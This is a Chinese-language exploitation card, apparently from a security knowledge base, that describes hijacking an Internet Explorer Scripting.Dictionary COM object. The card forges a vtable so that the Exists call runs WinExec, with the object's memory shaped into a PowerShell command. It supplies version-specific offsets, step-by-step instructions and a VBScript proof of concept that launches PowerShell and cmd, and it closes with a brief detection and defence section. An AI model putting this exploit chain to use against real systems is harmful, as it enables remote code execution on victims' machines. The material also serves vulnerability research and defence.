---
id: binary-pwn-browser-ie-com-object-command-string-fake-vtable-winexec-dispatch
title: 无 shellcode/ROP 的 COM dispatch 劫持：伪造 Scripting.Dictionary vtable 把 Exists 槽换成 WinExec，对象内存本身充当 ANSI 命令串（((((\..\ 路径抵消、引用计数预减成字符、pld 重定位 + PowerShell 块注释）
type: scenario
domain: binary
path: binary/pwn/browser
technique: ie-com-object-command-string-fake-vtable-winexec-dispatch
tags:
- browser
- ie
- vbscript
- com
- vtable
- winexec
- code-execution
- windows
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1306
  verified_at: '2026-12-15T19:29:30+08:00'
  notes: 已对照原文全文及图08-12核对：Scripting.Dictionary 0x40 布局(+0x14 引用计数、+0x3c pld 指针)、0x28282828 伪造 vtable 22 项 i=12 换 WinExec、引用计数 0x77->0x78 拼出 PowerShell.exe、pld 重定位 0x28281020、<#/#> 块注释、scrrun -0x11fc / kernel32 偏移 / WinExec +0x5d380(Win10 1809 17763.316)、CFG 不拦 WinExec 均与原文一致；未实机复现。
url: /docs/binary/pwn/browser/binary-pwn-browser-ie-com-object-command-string-fake-vtable-winexec-dispatch/
draft: false
kb_aliases:
- 对象即命令串
- COM 对象命令串 polyglot
- fake vtable WinExec
- Scripting.Dictionary vtable 劫持
- dispatch 劫持 WinExec
- 无 shellcode RCE
- pld 指针重定位
- WinExec 第一参数即 this
---

## 一句话结论

拿到任意读写后不必走 ROP/shellcode：把 `Scripting.Dictionary` COM 对象的 vtable 指针换成指向伪造 vtable（把 dispatch 时调用的 `Exists` 槽 index 12 换成 `kernel32!WinExec`），再让对象自身内存成为一条合法的 ANSI 命令串——dispatch 调用的第一个参数就是 `this`（对象地址），恰好是 WinExec 的 lpCmdLine。难点在于对象头几个调度必需的字段（vtable 指针 / 引用计数 / pld 指针）要同时是命令文本的合法字符，用 "(((("、`\..\`、引用计数预减 1、pld 重定位 + PowerShell 块注释化解。

## 原理

- **dispatch 调用目标可由数据控制**：VBScript 调 `dict.Exists "dummy"` 时，调度机制经对象 vtable 找函数指针再调用，调用约定第一个参数是 `this`（COM 对象指针）。把这个 vtable 槽换成 WinExec，调用就变成 `WinExec(this)`。
- **为什么 `this` 能当命令串**：WinExec 只需要第一个参数 lpCmdLine。既然原方法已经被 WinExec 取代，对象不必再作为正常 COM 对象工作，可把整块 0x40 字节对象改写成命令文本，只保留调度正常运行必需的少数字段。
- **Scripting.Dictionary 对象布局（0x40 字节）**：+0x00 主 vtable 指针（换成伪造 vtable 地址）；+0x14 引用计数（dispatch 期间 +1，值只需合法）；+0x3c 指向 0xc 字节 Per-LCID Dispatch 结构（pld）的指针。其余字段可随意覆盖。
- **vtable 指针与命令串共用前 4 字节**：伪造 vtable 放在 0x28282828，其 4 字节小端正好是 ASCII `((((`，是合法 Win32 路径组件；后接 `\..\` 用 Win32 路径词法规范化抵消这个假路径组件（磁盘上不需要存在名为 `((((` 的目录），命令形如 `((((\..\PowerShell.exe -Command ...`。
- **引用计数变字符**：+0x14 的引用计数 DWORD 在 dispatch 时 +1。把它最低字节预写成 `w`（0x77），+1 变 `x`（0x78）：命令里写 `PowerShell.ewe -Command`，调用时变成 `PowerShell.exe -Command`；该 DWORD 的其余字节本身就是命令文本字符。
- **pld 指针会破坏命令串**：+0x3c 的 pld 指针字节可能含 0x00 或 0x22（双引号），会提前截断 PowerShell 的 `-Command "..."`。对策：把 pld 结构（0xc 字节 = 3 个 DWORD）拷到固定地址 0x28281020（字节可控、无 0x00/0x22），把 pld 指针改为它；同时在被改写指针之前先写 `<#` 打开 PowerShell 块注释，让 +0x3c 的指针字节落在注释里，在对象尾部 +0x40 写 `#>` 关闭注释再写真正的 PowerShell 脚本（`Invoke-Command -ScriptBlock ([Scriptblock]::Create($a))`）。
- **伪造 vtable**：从真实 vtable 拷 22 项到 0x28282828（保持其它槽原值，减小崩溃副作用），只把 i=12（Dictionary.Exists 槽）替换为 WinExec。WinExec 地址用任意读解析：`scrrun = vtableOfDict - 0x11fc`；`kernel32 = ReadInt32(scrrun + 0x1fa4) - 0x23c90`；`winExec = kernel32 + 0x5d380`（这组偏移仅对应原文 Win10 1809 17763.316）。
- **缓解现状**：原文确认 Windows 10 的 CFG 不阻止经 vtable 调 WinExec（微软未将 WinExec/GetProcAddress 等列入 CFG 保护目标）；增强保护模式开启时生成的代码执行受 IE EPM AppContainer 约束。

## 触发条件

- 已在 IE 进程内获得任意读/写（例如 CVE-2019-0752 写原语经 VARIANT 数组转成，见关联卡）。
- 有 vtable 可定位的 COM 对象（如 `Scripting.Dictionary`/scrrun.dll）且已泄漏其地址与 vtable；已知或能用任意读解析 WinExec 偏移（本卡偏移为 Win10 1809 17763.316）。
- 能占住固定地址放伪造 vtable/pld（如大数组堆喷覆盖 0x28282828、0x28281020）。
- VBScript 可用：Win7 IE 默认可用；Win10 默认禁用 VBScript，原文借 CVE-2019-0768 让 VBScript 运行（非本链核心）。

## 利用步骤

1. 堆喷 `Scripting.Dictionary`（如 1001 个）取中间一个 `dict`，`LeakAddressOfObject(dict)` 得 addressOfDict，`ReadInt32(addressOfDict)` 得 vtableOfDict。
2. 由 vtableOfDict 算 scrrun 基址、读 `scrrun+0x1fa4` 得 kernel32 基址，加偏移得出 WinExec。
3. `dict.Exists "dummy"` 先调一次让 pld 生成；`ReadInt32(addressOfDict + 0x3c)` 取 pld，3 个 DWORD 拷到 0x28281020（fakePld）。
4. 在 0x28282828 建 22 项伪造 vtable：除 i=12 = WinExec 外，其余从 vtableOfDict 原样拷贝。
5. 用逐字节写（每个 ASCII 字符带 3 字节零尾）向 addressOfDict 起写命令串 `"((((\..\PowerShell.ewe -Command ""<#AAA..."` 到约 +0x3b；+0x3c 写 fakePld 指针；+0x40 写 `#>` 后接 `$a = ...Start-Process cmd ... /t:4f /k whoami /user... ; Invoke-Command -ScriptBlock ([Scriptblock]::Create($a))`（原文 VBScript 双写引号 + PowerShell 反引号转义）。
6. `On Error Resume Next` 后 `dict.Exists "dummy"` 触发 dispatch → WinExec("((((\..\PowerShell.exe -Command ..."))。
7. 收尾：把附近被覆盖的 vtable 指针等字段恢复，减少事后崩溃。

## PoC

```vbscript
Set dict = ar2(UBound(ar2) / 2)
addressOfDict = LeakAddressOfObject(dict)
vtableOfDict = ReadInt32(addressOfDict)
scrrun  = vtableOfDict - &h11fc
kernel32 = ReadInt32(scrrun + &h1fa4) - &h23c90
winExec = kernel32 + &h5d380

dict.Exists "dummy"                         ' 调一次以填充 pld
pld = ReadInt32(addressOfDict + &h3c)
fakePld = &h28281020
For i = 0 To 3 - 1
  WriteInt32With3ByteZeroTrailer fakePld + 4 * i, ReadInt32(pld + 4 * i)
Next

fakeVtable = &h28282828                     ' ASCII "(((("
For i = 0 To 21
  If i = 12 Then fptr = winExec Else fptr = ReadInt32(vtableOfDict + 4 * i)
  WriteInt32With3ByteZeroTrailer (fakeVtable + 4 * i), fptr
Next

WriteAsciiStringWith4ByteZeroTrailer addressOfDict, "((((\..\PowerShell.ewe -Command ""<#AAAA..."
WriteInt32With3ByteZeroTrailer addressOfDict + &h3c, fakePld
WriteAsciiStringWith4ByteZeroTrailer addressOfDict + &h40, "#>$a = ...Start-Process cmd ... /t:4f /k whoami /user... ; Invoke-Command -ScriptBlock ([Scriptblock]::Create($a))"

On Error Resume Next
dict.Exists "dummy"                         ' dispatch -> WinExec(this)
```

内存布局（触发前）：对象开头 `28 28 28 28 5c 2e 2e 5c 50 6f 77 65 72 53 68 65` = `((((\..\PowerShe`，下一行 `6c 6c 2e 65 77 65 20 2d 43 6f 6d 6d 61 6e 64 20` = `ll.ewe -Command `，+0x20 起 `22 3c 23 41 ...` = `"<#AAA...`，+0x3c 为 fakePld 指针。

## 变体与关联

- 同链卡：`binary-pwn-browser-ie-write-what-where-to-arbitrary-read-variant-array-vt-byref`（写原语→任意读 + addrof）、`binary-pwn-browser-ie-cve-2019-0752-idispatchex-putref-fastinvoke-scrollleft-write-what-where`（写原语来源）。
- 关联：[[binary-pwn-browser-ie-cve-2019-1208-vbsjoin-safearray-uaf-fake-dictionary-winexec]]——同为「假 Scripting.Dictionary 的 Exists 槽改 WinExec」收尾的另一条 IE 链（根因是 VBScript SafeArray UAF）。
- 变体：换其它 COM 对象或其它 dispatch 槽；WinExec 可换为「第一个参数可以是 this 指针」的其它 API；同一 polyglot 思路可让对象内存充当命令行、注册表路径等。
- 边界：pld 指针字节含 0x00/0x22 且不重定位/不加注释时命令串被截断；对象 0x40 布局与 scrrun/kernel32 偏移依赖 Windows 版本（需按目标版本重新解析）；EPM 开启时执行受限 AppContainer；无 VBScript 或无法生成 PUTREF 时前置链不成立。

## 检测与防御

- 检测：IE 进程内调用栈从 `Scripting.Dictionary` 方法直达 `WinExec`（参数指向堆内带 `..` 的可执行路径，如 `((((\..\PowerShell.exe`）；页面含 VBScript 大量 `CreateObject("Scripting.Dictionary")` 并对固定地址 0x28282828/0x28281020 附近写入；PowerShell/cmd 子进程父进程是 IE。
- 防御：修补前置任意读写漏洞；禁用 VBScript/停用 IE；CFG 拦不住经 vtable 的 WinExec（原文实测），靠 EPM/AppContainer 限制影响；监控 IE 派生进程与命令行异常路径。
